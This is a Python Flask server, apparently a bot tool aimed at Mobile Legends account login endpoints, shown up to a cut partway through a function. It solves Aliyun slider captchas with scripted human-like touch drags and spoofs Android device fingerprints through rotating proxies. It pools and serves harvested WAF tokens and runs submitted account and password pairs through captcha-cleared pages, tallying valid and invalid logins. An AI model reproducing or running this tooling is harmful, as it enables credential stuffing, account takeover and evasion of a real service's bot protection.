# -*- coding: utf-8 -*-
# author: Tyraaah
"""
hostserver.py — WAF Solver + login proxy + auto email-bind
"""
import hashlib, json, sys, time, random, string, threading, uuid, os, re, tempfile, shutil, subprocess, gzip, queue, math, asyncio
from collections import deque as _deque
from flask import Flask, Response, request, jsonify
from urllib.parse import quote as _url_quote
from datetime import datetime

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding='utf-8', errors='backslashreplace')
    except Exception:
        pass

try:
    from curl_cffi.requests import Session
except ImportError:
    print("[!] pip install curl_cffi flask"); sys.exit(1)

try:
    from cloakbrowser import launch_async
    _HAS_BROWSER = True
except ImportError:
    _HAS_BROWSER = False
    print("[!] cloakbrowser not installed — browser routes will 502", flush=True)

app = Flask(__name__)

LOGIN_URL  = 'https://accountmtapi.mobilelegends.com'
LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail'
MONITOR_KEY = 'ABCD1234'
HERE = os.path.dirname(os.path.abspath(__file__))
PORT = int(os.getenv("WAF_PORT", "5555"))

CYCLE_EVERY = int(os.getenv("WAF_CYCLE_EVERY", "100"))
_cycle_count = 0
_cycle_lock = threading.Lock()
STAGING_SLIDER_DIST = int(os.getenv("WAF_STAGING_SLIDER_DIST", "0"))

def _bump_cycle():
    global _cycle_count
    with _cycle_lock:
        _cycle_count += 1
        return _cycle_count, (_cycle_count % CYCLE_EVERY == 0)

def _reset_cycle():
    global _cycle_count
    with _cycle_lock:
        old = _cycle_count
        _cycle_count = 0
        return old

TOKEN_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'tokens.txt')
_token_file_lock = threading.Lock()
_token_save_queue = queue.Queue()

def _token_save_worker():
    while True:
        try:
            token_data = _token_save_queue.get()
        except Exception:
            continue
        try:
            atoken = token_data.get('u_atoken', '')
            asig = token_data.get('u_asig', '')
            if not asig:
                continue
            url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
            with _token_file_lock:
                with open(TOKEN_FILE, 'a', encoding='utf-8') as f:
                    f.write(url + '\n')
            _register_token_url(asig, url)
        except Exception as e:
            print(f"  \033[91m* Token save failed: {e}\033[0m", flush=True)
        finally:
            try:
                _token_save_queue.task_done()
            except Exception:
                pass

threading.Thread(target=_token_save_worker, daemon=True, name="token-save").start()

def _save_token_url(token_data):
    try:
        if token_data.get('u_asig'):
            _token_save_queue.put_nowait(token_data)
    except queue.Full:
        pass

PROXIES = []

def _load_proxies(path):
    global PROXIES
    try:
        with open(path, 'r') as f:
            raw = [line.strip() for line in f if line.strip()]
        seen = set()
        for p in raw:
            if p not in seen:
                seen.add(p)
                PROXIES.append(f"http://{p}")
        print(f"  \033[93m* Loaded {len(PROXIES)} unique proxies from {path}\033[0m", flush=True)
    except FileNotFoundError:
        print(f"  \033[91m* Proxy file not found: {path}\033[0m", flush=True)

def _get_proxy():
    if not PROXIES:
        return None
    p = random.choice(PROXIES)
    return {'http': p, 'https': p}

DEVICES = [
    {'model':'SM-A055F','build':'AP3A.240905.015.A2','ver':'15','imp':'chrome','cv':'131.0.6778.200','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'SM-A155F','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'128.0.6613.146','brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'SM-G990B','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'126.0.6478.188','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'Pixel 7', 'build':'AP2A.240905.003',   'ver':'14','imp':'chrome','cv':'130.0.6723.116','brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'Pixel 8', 'build':'AP3A.241005.015',   'ver':'15','imp':'chrome','cv':'131.0.6778.135','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'Redmi Note 12','build':'TP1A.220624.014','ver':'13','imp':'chrome','cv':'124.0.6367.179','brand':'"Chromium";v="124","Not-A.Brand";v="99"'},
    {'model':'Redmi Note 13','build':'UKQ1.231108.001','ver':'14','imp':'chrome','cv':'129.0.6668.100','brand':'"Chromium";v="129","Not=A?Brand";v="8"'},
    {'model':'POCO X5',  'build':'UKQ1.230917.001',  'ver':'14','imp':'chrome','cv':'127.0.6533.103','brand':'"Chromium";v="127","Not)A;Brand";v="99"'},
    {'model':'POCO F5',  'build':'UKQ1.230917.001',  'ver':'14','imp':'chrome','cv':'125.0.6422.165','brand':'"Chromium";v="125","Not.A/Brand";v="24"'},
    {'model':'vivo Y36', 'build':'TP1A.220624.014',  'ver':'13','imp':'chrome','cv':'123.0.6312.118','brand':'"Chromium";v="123","Not:A-Brand";v="8"'},
    {'model':'vivo V29', 'build':'UP1A.231005.007',  'ver':'14','imp':'chrome','cv':'130.0.6723.86', 'brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'OPPO A78', 'build':'TP1A.220624.014',  'ver':'13','imp':'chrome','cv':'126.0.6478.122','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'realme 11','build':'UKQ1.231108.001',  'ver':'14','imp':'chrome','cv':'128.0.6613.88', 'brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'Samsung Galaxy A54','build':'UP1A.231005.007','ver':'14','imp':'chrome','cv':'129.0.6668.70','brand':'"Chromium";v="129","Not=A?Brand";v="8"'},
    {'model':'Infinix Note 30','build':'TP1A.220624.014','ver':'13','imp':'chrome','cv':'124.0.6367.113','brand':'"Chromium";v="124","Not-A.Brand";v="99"'},
    {'model':'Tecno Spark 10','build':'TP1A.220624.014','ver':'12','imp':'chrome','cv':'122.0.6261.119','brand':'"Chromium";v="122","Not(A:Brand";v="24"'},
]

def _make_ua(dev):
    return (f"Mozilla/5.0 (Linux; Android {dev['ver']}; {dev['model']} "
            f"Build/{dev['build']}; wv) AppleWebKit/537.36 (KHTML, like Gecko) "
            f"Version/4.0 Chrome/{dev['cv']} Mobile Safari/537.36;UniWebView;mtakit")

def _make_sec_headers(dev):
    return {
        'Sec-Ch-Ua':          f'{dev["brand"]}',
        'Sec-Ch-Ua-Mobile':   '?1',
        'Sec-Ch-Ua-Platform': '"Android"',
        'Sec-Ch-Ua-Full-Version': dev['cv'],
        'Sec-Ch-Ua-Model':    f'"{dev["model"]}"',
        'Sec-Ch-Ua-Platform-Version': f'"{dev["ver"]}.0.0"',
    }

waf_sessions = {}
waf_sessions_lock = threading.Lock()

def _store_session(sid, dev, proxy, ua, sess):
    with waf_sessions_lock:
        waf_sessions[sid] = {'dev': dev, 'proxy': proxy, 'ua': ua, 'sess': sess, 'ts': time.time()}
        if len(waf_sessions) > 32:
            now = time.time()
            expired = [k for k, v in waf_sessions.items() if now - v['ts'] > 300]
            for k in expired:
                del waf_sessions[k]

TOKEN_EXPIRY = 120
lock        = threading.Lock()
token_pool  = _deque()
used_sigs   = set()
known_sigs  = set()
total_ok    = 0
total_fail  = 0
total_valid   = 0
total_invalid = 0
t_start     = time.time()
logs        = _deque(maxlen=200)

consumer_stats = {}
consumer_lock  = threading.Lock()

TIMEOUT_WATCHDOG = int(os.getenv("WAF_TIMEOUT_WATCHDOG", "6"))
DEAD_BATCH_THRESHOLD = int(os.getenv("WAF_DEAD_BATCH", "40"))
DEAD_BATCH_WINDOW = float(os.getenv("WAF_DEAD_BATCH_WINDOW", "180"))
WATCHDOG_COOLDOWN = float(os.getenv("WAF_WATCHDOG_COOLDOWN", "30"))
_consecutive_timeouts = 0
_timeout_lock = threading.Lock()
_last_watchdog_reset = 0.0
_dead_streak = 0
_dead_ok_since_reset = 0
_dead_first_ts = 0.0
_dead_lock = threading.Lock()

_kill_gen = 0
_kill_gen_lock = threading.Lock()

def _bump_kill_gen():
    global _kill_gen
    with _kill_gen_lock:
        _kill_gen += 1
        return _kill_gen

def _current_kill_gen():
    with _kill_gen_lock:
        return _kill_gen

def _watchdog_reset():
    _bump_kill_gen()
    _reset_cycle()
    with pending_logins_lock:
        dropped = len(pending_logins)
        _solving_sids = {e.get('id') for e in pending_logins.values()
                         if e.get('status') == 'solving'}
        pending_logins.clear()
    with waf_sessions_lock:
        if _solving_sids:
            for k in [k for k in waf_sessions if k not in _solving_sids]:
                del waf_sessions[k]
        else:
            waf_sessions.clear()
    drained = 0
    while not _PREFETCH_QUEUE.empty():
        try:
            _PREFETCH_QUEUE.get_nowait()
            drained += 1
        except Exception:
            break
    print(f"  \033[93m* WATCHDOG RESET * dropped={dropped} drained={drained}\033[0m", flush=True)
    try:
        _log(f"watchdog reset: dropped={dropped} drained={drained}")
    except Exception:
        pass

def _record_timeout():
    global _consecutive_timeouts, _last_watchdog_reset
    with _timeout_lock:
        _consecutive_timeouts += 1
        streak = _consecutive_timeouts
        now = time.time()
        if streak < TIMEOUT_WATCHDOG:
            return False
        if now - _last_watchdog_reset < WATCHDOG_COOLDOWN:
            return False
        _last_watchdog_reset = now
        _consecutive_timeouts = 0
    print(f"  \033[93m* WATCHDOG: {streak} consecutive timeouts * reset\033[0m", flush=True)
    _watchdog_reset()
    return True

def _record_alive():
    global _consecutive_timeouts
    with _timeout_lock:
        _consecutive_timeouts = 0

def record_login_verdict(kind):
    global _dead_streak, _dead_ok_since_reset, _dead_first_ts
    now = time.time()
    with _dead_lock:
        if kind == "valid":
            _dead_ok_since_reset += 1
            _dead_streak = 0
            _dead_first_ts = 0.0
            return False
        if kind != "invalid":
            return False
        _dead_streak += 1
        if _dead_first_ts == 0.0:
            _dead_first_ts = now
        streak = _dead_streak
        ok = _dead_ok_since_reset
        span = now - _dead_first_ts
    if ok > 0:
        return False
    if streak < DEAD_BATCH_THRESHOLD:
        return False
    if span > DEAD_BATCH_WINDOW:
        return False
    with _dead_lock:
        if _dead_ok_since_reset > 0:
            return False
        _dead_streak = 0
        _dead_first_ts = 0.0
    print(f"  \033[91m* DEAD BATCH: {streak} INVALID in {span:.0f}s * reset\033[0m", flush=True)
    _watchdog_reset()
    return True

pending_logins = {}
pending_logins_lock = threading.RLock()

def _track_consumer(ip):
    with consumer_lock:
        if ip not in consumer_stats:
            consumer_stats[ip] = {'count': 0, 'first': time.time(), 'last': 0}
        consumer_stats[ip]['count'] += 1
        consumer_stats[ip]['last'] = time.time()

_token_url_map      = {}
_token_url_map_lock = threading.Lock()

def _register_token_url(asig, url_line):
    with _token_url_map_lock:
        _token_url_map[asig] = url_line

def _cleanup_expired_tokens():
    while True:
        try:
            time.sleep(10)
            now = time.time()
            expired_sigs = set()
            with lock:
                active_sigs = {t.get('u_asig', '') for t in token_pool}
                _used_snap = set(used_sigs)
            with _token_url_map_lock:
                sigs_to_check = list(_token_url_map.keys())
            for sig in sigs_to_check:
                if sig in _used_snap or sig not in active_sigs:
                    expired_sigs.add(sig)
            if not expired_sigs:
                continue
            with _token_file_lock:
                if not os.path.exists(TOKEN_FILE):
                    continue
                with open(TOKEN_FILE, 'r', encoding='utf-8') as f:
                    lines = f.readlines()
                new_lines = []
                removed = 0
                for line in lines:
                    line_stripped = line.strip()
                    if not line_stripped:
                        continue
                    m = re.search(r'u_asig=([^&\s]+)', line_stripped)
                    if m and m.group(1) in expired_sigs:
                        removed += 1
                        continue
                    new_lines.append(line)
                if removed > 0:
                    with open(TOKEN_FILE, 'w', encoding='utf-8') as f:
                        f.writelines(new_lines)
                    _log(f"* Cleaned {removed} expired tokens from file", True)
            with _token_url_map_lock:
                for sig in expired_sigs:
                    _token_url_map.pop(sig, None)
        except Exception as e:
            print(f"  \033[91m* Token cleanup error: {e}\033[0m", flush=True)

threading.Thread(target=_cleanup_expired_tokens, daemon=True).start()

def _log(msg, ok=True):
    logs.append({'ts': datetime.now().strftime('%H:%M:%S'), 'msg': msg, 'ok': ok})

WAF_FETCH_URL       = 'https://accountmtapi.mobilelegends.com/'
WARM_SIZE           = int(os.environ.get('WAF_WARM_PAGES', '4'))
WARM_REBUILD_USE    = int(os.environ.get('WAF_WARM_REBUILD', '20'))
POLL_INTERVAL_S     = float(os.environ.get('WAF_POLL_INTERVAL', '0.08'))
WAF_FETCH_TIMEOUT_S = int(os.environ.get('WAF_SOLVE_TIMEOUT', '45'))
FETCH_TIMEOUT_MS    = int(os.environ.get('WAF_FETCH_TIMEOUT_MS', '30000'))
_DEBUG = os.environ.get('WAF_DEBUG', '1') != '0'
def dbg(m):
    if _DEBUG: print(f"  DBG {m}", flush=True)

_waf_browser      = None
_waf_browser_lock = threading.Lock()
_waf_loop         = None
_waf_loop_ready   = threading.Event()

_warm_queue   = None
_warm_init    = None
_warm_browser = None

def _ensure_waf_loop():
    global _waf_loop
    with _waf_browser_lock:
        if _waf_loop is not None:
            return _waf_loop
        _waf_loop = asyncio.new_event_loop()
        def _run():
            asyncio.set_event_loop(_waf_loop)
            _waf_loop_ready.set()
            _waf_loop.run_forever()
        threading.Thread(target=_run, daemon=True, name="waf-loop").start()
        _waf_loop_ready.wait(timeout=5)
        return _waf_loop

async def _get_waf_browser():
    global _waf_browser
    if _waf_browser is None:
        _waf_browser = await launch_async(headless=False, humanize=True)
    return _waf_browser

async def _make_warm_page(browser, wid=0):
    ctx = await browser.new_context(has_touch=True)
    page = await ctx.new_page()
    page.set_default_timeout(25000)
    try:
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=30000)
    except Exception as e:
        dbg(f"w{wid} goto failed: {str(e)[:120]}")
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=4000)
        ok, reason = await _solve_waf_in_page(page, ctx, wid)
        if ok:
            await asyncio.sleep(0.5)
    except Exception:
        pass
    for _ in range(20):
        try:
            has_waf = await page.evaluate(
                "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if not has_waf:
                break
        except Exception:
            break
        await asyncio.sleep(0.3)
    return (ctx, page, wid, 0)

async def _init_warm_pool():
    global _warm_queue, _warm_browser, _warm_init
    if _warm_queue is not None:
        return
    _warm_browser = await _get_waf_browser()
    _warm_queue = asyncio.Queue()
    _warm_init = asyncio.Event()
    async def _prime():
        for wid in range(WARM_SIZE):
            try:
                item = await _make_warm_page(_warm_browser, wid)
                _warm_queue.put_nowait(item)
            except Exception as e:
                print(f"  \033[91m* warm prime err w{wid}: {e}\033[0m", flush=True)
        _warm_init.set()
        print(f"  \033[92m* Warm pool ready ({WARM_SIZE} pages)\033[0m", flush=True)
    asyncio.ensure_future(_prime())

async def _acquire_warm():
    if _warm_queue is None:
        await _init_warm_pool()
    try:
        await asyncio.wait_for(_warm_init.wait(), timeout=30)
    except asyncio.TimeoutError:
        pass
    try:
        return await asyncio.wait_for(_warm_queue.get(), timeout=30)
    except asyncio.TimeoutError:
        browser = _warm_browser or await _get_waf_browser()
        return await _make_warm_page(browser, 0)

async def _rearm(ctx, page, wid, uses):
    try:
        if uses + 1 >= WARM_REBUILD_USE:
            try: await ctx.close()
            except Exception: pass
            browser = _warm_browser or await _get_waf_browser()
            _warm_queue.put_nowait(await _make_warm_page(browser, wid))
            return
        await page.goto("about:blank", wait_until="commit", timeout=8000)
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=20000)
        try:
            has_slider = await page.evaluate(
                "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if has_slider:
                ok, reason = await _solve_waf_in_page(page, ctx, wid)
                if ok:
                    await asyncio.sleep(0.5)
        except Exception:
            pass
        for _ in range(20):
            try:
                still = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                if not still:
                    break
            except Exception:
                break
            await asyncio.sleep(0.3)
        _warm_queue.put_nowait((ctx, page, wid, uses + 1))
    except Exception:
        try: await ctx.close()
        except Exception: pass
        try:
            browser = _warm_browser or await _get_waf_browser()
            _warm_queue.put_nowait(await _make_warm_page(browser, wid))
        except Exception:
            pass

def _spawn_rearm(ctx, page, wid, uses):
    asyncio.ensure_future(_rearm(ctx, page, wid, uses))

FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

def _abortable_fetch_js(body, var_name="__loginPromise",
                        abort_var="__loginAbort", timeout_ms=None):
    if timeout_ms is None:
        timeout_ms = FETCH_TIMEOUT_MS
    return (
        f"(()=>{{"
        f"try{{if(window.{abort_var})window.{abort_var}.abort();}}catch(e){{}}"
        f"const ctl=new AbortController();"
        f"window.{abort_var}=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort();}}catch(e){{}}}},{timeout_ms});"
        f"window.{var_name}=fetch('{WAF_FETCH_URL}',{{method:'POST',credentials:'include',"
        f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm));"
        f"}})();"
    )

def _abort_js(var_name, abort_var):
    return (f"()=>{{try{{if(window.{abort_var})window.{abort_var}.abort()}}"
            f"catch(e){{}};"
            f"try{{delete window.{var_name}}}catch(e){{}};"
            f"try{{delete window.{abort_var}}}catch(e){{}}}}")

async def _collect_cookies(ctx):
    cookies = {}
    try:
        for ck in await ctx.cookies():
            cookies[ck['name']] = ck['value']
    except Exception:
        pass
    return cookies

async def _dispatch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y),
                            "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    try:
        await cdp.send("Input.dispatchTouchEvent",
                       {"type": etype, "touchPoints": pts})
    except Exception:
        pass

async def _human_drag(ctx, page, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        acc_end = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > acc_end:
                x = acc_end
                break
            pts.append({"x": x, "d": R(6, 12)})
        nf = 4 + int(random.random() * 3)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1:
                break
            x += step
            pts.append({"x": x, "d": R(2, 5)})
        pts.append({"x": dist + R(1.5, 3), "d": R(6, 11)})
        pts.append({"x": dist + R(-1, 1),   "d": R(5, 9)})
        pts.append({"x": dist,              "d": R(3, 6)})
        await _dispatch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _dispatch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception as e:
        print(f"  \033[91m* drag err: {e}\033[0m", flush=True)
        return False

async def _solve_waf_in_page(page, ctx, wid=0):
    try:
        present = await page.evaluate(
            "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception:
        present = False
    if not present:
        return True, "no_slider"

    try:
        await page.wait_for_function(
            "()=>{const s=document.getElementById('aliyunCaptcha-sliding-slider');"
            "if(!s) return false;"
            "const r=s.getBoundingClientRect();"
            "return r.width>10 && r.height>10;}",
            timeout=5000)
    except Exception:
        return False, "slider_not_ready"

    box = await page.evaluate(r"""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box:
        return False, "no_box"

    try:
        pre_acw = {c["name"] for c in await ctx.cookies() if c["name"].startswith("acw")}
    except Exception:
        pre_acw = set()

    _slider_fallback = float(STAGING_SLIDER_DIST) if STAGING_SLIDER_DIST > 0 else 280.0
    dist = min(290.0, max(40.0, box.get("mt", _slider_fallback)))
    verify_ok = {"value": False}

    async def on_response(response):
        url = response.url or ""
        if not any(k in url for k in ("verify","slideVerify","captcha","_____tmd_____")):
            return
        try:
            text = await response.text()
            if ('"VerifyResult":true' in text
                or '"success":true' in text
                or '"Success":true' in text):
                verify_ok["value"] = True
        except Exception:
            pass
    page.on("response", on_response)

    sx = box["x"] + box["w"] / 2
    sy = box["y"] + box["h"] / 2
    dragged = await _human_drag(ctx, page, sx, sy, dist)

    solved, reason = False, ("drag_failed" if not dragged else "slider_still_visible")
    if dragged:
        for _ in range(60):
            if verify_ok["value"]:
                solved, reason = True, "verify_confirmed"; break
            try:
                names = {c["name"] for c in await ctx.cookies()}
            except Exception:
                names = set()
            if {n for n in names if n.startswith("acw")} - pre_acw:
                solved, reason = True, "acw_cookie"; break
            try:
                still = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception:
                still = True
            if not still:
                await asyncio.sleep(0.25)
                try:
                    names = {c["name"] for c in await ctx.cookies()}
                except Exception:
                    names = set()
                if {n for n in names if n.startswith("acw")} - pre_acw:
                    solved, reason = True, "acw_cookie_after_hide"
                else:
                    reason = "hidden_no_cookie"
                break
            await asyncio.sleep(0.08)

    try: page.remove_listener("response", on_response)
    except Exception: pass
    return solved, reason

async def _poll_login_attempt(page, ctx, wid, promise_var, abort_var,
                              attempt_idx, max_wait_s):
    started = time.time()
    solved = False
    while time.time() - started < max_wait_s:
        try:
            combined = await page.evaluate("""async(pvar)=>{
                const slider = !!document.getElementById('aliyunCaptcha-sliding-slider');
                if (slider) return {slider:true, res:'__PENDING__'};
                if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 50));
                const res = await Promise.race([window[pvar], t]);
                return {slider:false, res};
            }""", promise_var)
        except Exception:
            combined = {"slider": False, "res": "__PENDING__"}

        if combined.get("res") and combined["res"] != "__PENDING__":
            return combined["res"], solved, "fetch_done"

        if combined.get("slider"):
            ok, _r = await _solve_waf_in_page(page, ctx, wid)
            if ok:
                solved = True
                re_submit_deadline = time.time() + 8
                while time.time() < re_submit_deadline:
                    try:
                        combined2 = await page.evaluate("""async(pvar)=>{
                            if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                            const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 100));
                            const res = await Promise.race([window[pvar], t]);
                            return {slider:!!document.getElementById('aliyunCaptcha-sliding-slider'), res};
                        }""", promise_var)
                    except Exception:
                        combined2 = {"slider": False, "res": "__PENDING__"}
                    if combined2.get("res") and combined2["res"] != "__PENDING__":
                        return combined2["res"], solved, "post_solve"
                    if combined2.get("slider"):
                        break
                    await asyncio.sleep(0.1)
                if time.time() >= re_submit_deadline:
                    return None, solved, "post_solve_no_resubmit"
            else:
                await asyncio.sleep(0.3)

        await asyncio.sleep(POLL_INTERVAL_S)

    return None, solved, "poll_timeout"

async def _async_fetch_waf_browser():
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None

    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    email = 'p_' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=10)) + '@sv.dev'
    pwd   = 'x' + str(random.randint(100, 9999))
    body  = _body3(email, pwd)

    try:
        await _get_waf_browser()
        await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm()
    except Exception as e:
        return None, {}, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}", sid

    txt = ""
    try:
        for attempt in range(1, 4):
            for _gi in range(15):
                try:
                    has_waf = await page.evaluate(
                        "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception:
                    has_waf = False
                if not has_waf:
                    break
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                if ok_clr:
                    await asyncio.sleep(0.4)
                else:
                    await asyncio.sleep(0.5)

            promise_var = f"__wafPromise{attempt}"
            abort_var   = f"__wafAbort{attempt}"
            fetch_js = _abortable_fetch_js(
                body, var_name=promise_var, abort_var=abort_var,
                timeout_ms=FETCH_TIMEOUT_MS)
            try:
                await page.evaluate(fetch_js)
            except Exception:
                await asyncio.sleep(0.3)
                continue

            per_attempt_budget = max(15, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res:
                txt = res
                break
            try:
                await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception:
                pass
            await asyncio.sleep(0.2)

        for attempt in range(1, 4):
            try:
                await page.evaluate(_abort_js(f"__wafPromise{attempt}",
                                              f"__wafAbort{attempt}"))
            except Exception:
                pass

        cookies = await _collect_cookies(ctx)

        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
            for k, v in cookies.items():
                sess.cookies.set(k, v)
            _store_session(sid, dev, _get_proxy(), _make_ua(dev), sess)
        except Exception:
            pass

        _spawn_rearm(ctx, page, wid, uses)

        if txt and txt.strip().startswith("{"):
            try:
                html = await page.content()
            except Exception:
                html = "<html><body>waf_clear</body></html>"
            return _inject_base(html), cookies, None, sid
        if not txt:
            return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"):
            return None, cookies, txt, sid
        try:
            html = await page.content()
        except Exception:
            html = "<html><body>waf_clear</body></html>"
        return _inject_base(html), cookies, None, sid

    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses)
        except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid

def _fetch_waf():
    if not _HAS_BROWSER:
        err = "browser_not_available — install cloakbrowser"
        _log(err, False)
        return None, {}, err, None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(_async_fetch_waf_browser(), loop)
    try:
        return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 30)
    except Exception as e:
        return None, {}, f"timeout_or_error:{e}", None

async def _async_browser_login(account, password):
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None

    sid = uuid.uuid4().hex[:16]
    dev = random.choice(DEVICES)
    body = _body3(account, password)

    try:
        await _get_waf_browser()
        await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm()
    except Exception as e:
        return None, {}, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}", sid

    txt = ""
    try:
        for attempt in range(1, 5):
            for _gi in range(15):
                try:
                    has_waf = await page.evaluate(
                        "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception:
                    has_waf = False
                if not has_waf:
                    break
                ok_clr, _clr_r = await _solve_waf_in_page(page, ctx, wid)
                if ok_clr:
                    await asyncio.sleep(0.4)
                else:
                    await asyncio.sleep(0.5)

            promise_var = f"__loginPromise{attempt}"
            abort_var   = f"__loginAbort{attempt}"
            fetch_js = _abortable_fetch_js(
                body, var_name=promise_var, abort_var=abort_var,
                timeout_ms=FETCH_TIMEOUT_MS)

            try:
                await page.evaluate(fetch_js)
            except Exception:
                await asyncio.sleep(0.3)
                continue

            per_attempt_budget = max(15, WAF_FETCH_TIMEOUT_S - 5)
            res, _did_solve, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=per_attempt_budget)
            if res:
                txt = res
                break

            try:
                await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception:
                pass

            if reason in ("post_solve_no_resubmit", "poll_timeout"):
                await asyncio.sleep(0.2)
                continue
            else:
                break

        for attempt in range(1, 5):
            try:
                await page.evaluate(_abort_js(f"__loginPromise{attempt}",
                                              f"__loginAbort{attempt}"))
            except Exception:
                pass

        cookies = await _collect_cookies(ctx)

        try:
            sess = Session(impersonate=dev['imp'], verify=False, proxies=_get_proxy())
            for k, v in cookies.items():
                sess.cookies.set(k, v)
            _store_session(sid, dev, _get_proxy(), _make_ua(dev), sess)
        except Exception:
            pass

        _spawn_rearm(ctx, page, wid, uses)

        if not txt:
            return None, cookies, "timeout_poll", sid
        if txt.startswith("FETCH_ERR"):
            return None, cookies, txt, sid
        return txt, cookies, None, sid

    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses)
        except Exception: pass
        return None, {}, f"browser_error:{type(e).__name__}:{str(e)[:120]}", sid

def _browser_login(account, password):
    if not _HAS_BROWSER:
        return None, {}, "browser_not_available", None
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(
        _async_browser_login(account, password), loop)
    try:
        return fut.result(timeout=WAF_FETCH_TIMEOUT_S + 60)
    except Exception as e:
        return None, {}, f"timeout_or_error:{e}", None

# ══════════════════════════════════════════════════════════════════════════
#  BROWSER OP — fire an arbitrary `op` through a WAF-solved warm page
# ══════════════════════════════════════════════════════════════════════════
async def _async_browser_op(op, params, cookies=None):
    if not _HAS_BROWSER:
        return None, "browser_not_available"

    body = json.dumps({
        "op": op, "sign": _waf_sign(op, params),
        "params": dict(params, country=""), "lang": "en",
    }, separators=(",", ":"))

    try:
        await _get_waf_browser()
        await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm()
    except Exception as e:
        return None, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}"

    try:
        if cookies:
            cookie_list = []
            for k, v in cookies.items():
                try:
                    cookie_list.append({
                        'name': k, 'value': str(v),
                        'domain': '.mobilelegends.com', 'path': '/',
                    })
                except Exception:
                    pass
            if cookie_list:
                try:
                    await ctx.add_cookies(cookie_list)
                except Exception as e:
                    dbg(f"cookie add err: {str(e)[:80]}")

        for _gi in range(15):
            try:
                has_waf = await page.evaluate(
